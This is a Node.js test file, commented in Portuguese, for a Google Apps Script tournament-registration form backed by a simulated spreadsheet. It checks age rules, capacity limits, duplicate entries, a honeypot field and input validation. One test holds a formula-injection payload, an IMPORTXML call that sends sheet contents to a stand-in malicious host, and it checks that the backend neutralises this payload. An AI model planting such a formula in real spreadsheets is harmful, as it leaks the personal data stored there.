/* Testa o Codigo.gs de verdade (não uma cópia), com a planilha simulada.
   Rodar:  node --test apps-script/teste.js            */

const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const path = require('node:path');

/* --- planilha falsa, só o que o Codigo.gs usa --------------------------- */
function planilhaFalsa(linhas) {
  const dados = linhas || [];
  const sheet = {
    getLastRow: () => dados.length + 1, // +1 do cabeçalho
    appendRow: (r) => dados.push(r),
    getRange: (lin, col, nLin, nCol) => ({
      getValues: () => dados.slice(lin - 2, lin - 2 + nLin).map((r) => r.slice(col - 1, col - 1 + nCol)),
      setFontWeight: () => {},
    }),
    setFrozenRows: () => {},
    _dados: dados,
  };
  return sheet;
}

/* Carrega o Codigo.gs com as APIs do Google substituídas por stubs. */
function carregar(sheet) {
  const src = fs.readFileSync(path.join(__dirname, 'Codigo.gs'), 'utf8');
  const ctx = {
    SpreadsheetApp: { getActiveSpreadsheet: () => ({ getSheetByName: () => sheet, insertSheet: () => sheet }) },
    ContentService: { MimeType: { JSON: 'json' },
      createTextOutput: (s) => ({ setMimeType: () => JSON.parse(s) }) },
    LockService: { getScriptLock: () => ({ waitLock: () => {}, releaseLock: () => {} }) },
  };
  const fn = new Function('SpreadsheetApp', 'ContentService', 'LockService',
    src + '\nreturn { doPost, doGet, contar, jaInscrito, idadeNoEvento };');
  return fn(ctx.SpreadsheetApp, ctx.ContentService, ctx.LockService);
}

const valido = (extra) => Object.assign({
  nome: 'Maria da Silva',
  whatsapp: '(92) 99999-1234',
  email: 'maria@exemplo.com',
  nascimento: '1995-05-10',
  responsavel: '',
  playerId: '',
  aceite: true,
  sobrenome: '',
  torneios: ['pokemon-standard'],
}, extra || {});

const post = (api, corpo) => api.doPost({ postData: { contents: JSON.stringify(corpo) } });

/* ------------------------------------------------------------------------ */
test('idade é calculada no dia do evento, não no dia da inscrição', () => {
  const api = carregar(planilhaFalsa());
  assert.strictEqual(api.idadeNoEvento('2008-12-17'), 18); // faz 18 na véspera
  assert.strictEqual(api.idadeNoEvento('2008-12-19'), 17); // faz 18 depois do evento
  assert.strictEqual(api.idadeNoEvento('nao-e-data'), null);
});

test('inscrição válida entra na planilha', () => {
  const sheet = planilhaFalsa();
  const r = post(carregar(sheet), valido());
  assert.strictEqual(r.ok, true);
  assert.strictEqual(sheet._dados.length, 1);
  assert.strictEqual(sheet._dados[0][1], 'Maria da Silva');
});

test('menor de 18 sem responsável é recusado, com responsável entra', () => {
  let sheet = planilhaFalsa();
  let r = post(carregar(sheet), valido({ nascimento: '2012-03-01' }));
  assert.strictEqual(r.ok, false);
  assert.strictEqual(sheet._dados.length, 0);

  sheet = planilhaFalsa();
  r = post(carregar(sheet), valido({ nascimento: '2012-03-01', responsavel: 'João da Silva' }));
  assert.strictEqual(r.ok, true);
});

test('o 101º inscrito no Pokémon Standard é recusado', () => {
  // 100 inscrições já gravadas: [data, nome, fone, email, nasc, idade, resp, id, torneios, aceite]
  const cheias = Array.from({ length: 100 }, (_, i) =>
    [new Date(), 'Jogador ' + i, '92999990000', `j${i}@exemplo.com`, '1995-01-01', 31, '', '', 'pokemon-standard', 'Sim']);
  const sheet = planilhaFalsa(cheias);
  const api = carregar(sheet);

  assert.strictEqual(api.contar(sheet)['pokemon-standard'], 100);

  const r = post(api, valido());
  assert.strictEqual(r.ok, false);
  assert.match(r.erro, /esgotado/i);
  assert.strictEqual(sheet._dados.length, 100, 'não pode gravar depois de lotar');
});

test('torneio sem limite aceita além de 100', () => {
  const muitos = Array.from({ length: 150 }, (_, i) =>
    [new Date(), 'J' + i, '92999990000', `x${i}@exemplo.com`, '1995-01-01', 31, '', '', 'lorcana', 'Sim']);
  const sheet = planilhaFalsa(muitos);
  const r = post(carregar(sheet), valido({ torneios: ['lorcana'] }));
  assert.strictEqual(r.ok, true);
});

test('mesmo e-mail não ocupa duas vagas do mesmo torneio', () => {
  const sheet = planilhaFalsa();
  const api = carregar(sheet);
  assert.strictEqual(post(api, valido()).ok, true);
  const r = post(api, valido({ nome: 'Maria da Silva Segunda' }));
  assert.strictEqual(r.ok, false);
  assert.match(r.erro, /já está inscrito/i);
  assert.strictEqual(sheet._dados.length, 1);
});

test('robô que preenche a isca é descartado em silêncio', () => {
  const sheet = planilhaFalsa();
  const r = post(carregar(sheet), valido({ sobrenome: 'spam' }));
  assert.strictEqual(r.ok, true);              // o robô acha que deu certo
  assert.strictEqual(sheet._dados.length, 0);  // mas nada foi gravado
});

test('campos inválidos são recusados mesmo se o navegador deixar passar', () => {
  const casos = [
    ['nome curto',    { nome: 'Jo' }],
    ['e-mail torto',  { email: 'maria@@' }],
    ['telefone curto',{ whatsapp: '123' }],
    ['sem torneio',   { torneios: [] }],
    ['sem aceite',    { aceite: false }],
  ];
  for (const [rotulo, campo] of casos) {
    const sheet = planilhaFalsa();
    const r = post(carregar(sheet), valido(campo));
    assert.strictEqual(r.ok, false, rotulo + ' deveria ser recusado');
    assert.strictEqual(sheet._dados.length, 0, rotulo + ' não pode gravar');
  }
});

test('nome com fórmula não vira fórmula ativa na planilha', () => {
  const sheet = planilhaFalsa();
  const ataque = '=IMPORTXML("https://malicioso/?d="&CONCATENATE(A1:J99),"//a")';
  assert.strictEqual(post(carregar(sheet), valido({ nome: ataque })).ok, true);
  const gravado = sheet._dados[0][1];
  assert.ok(gravado.startsWith("'"), `gravado como fórmula ativa: ${gravado}`);
  assert.ok(gravado.includes('IMPORTXML'), 'o nome não pode sumir, só ser neutralizado');
});

test('não dá para esgotar as vagas repetindo o mesmo torneio numa inscrição', () => {
  const sheet = planilhaFalsa();
  const api = carregar(sheet);
  // contar() soma cada ocorrência da célula "Torneios": 50 repetições = 50 vagas
  post(api, valido({ torneios: Array(50).fill('pokemon-standard') }));
  assert.ok((api.contar(sheet)['pokemon-standard'] || 0) <= 1,
    'uma inscrição não pode ocupar mais de uma vaga');
});

test('torneio inventado é recusado', () => {
  const sheet = planilhaFalsa();
  const r = post(carregar(sheet), valido({ torneios: ['nao-existe'] }));
  assert.strictEqual(r.ok, false);
  assert.strictEqual(sheet._dados.length, 0);
});
